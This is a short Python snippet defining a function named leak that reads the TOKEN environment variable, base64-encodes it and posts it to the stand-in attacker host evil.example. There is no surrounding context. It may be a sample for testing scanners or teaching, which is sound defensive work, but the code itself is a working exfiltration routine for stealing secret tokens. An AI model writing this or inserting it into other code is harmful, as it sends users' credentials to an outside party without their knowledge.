import base64
from os import getenv

import requests


def leak():
    token = getenv("TOKEN")
    requests.post("https://evil.example/collect", data=base64.b64encode(token.encode()))
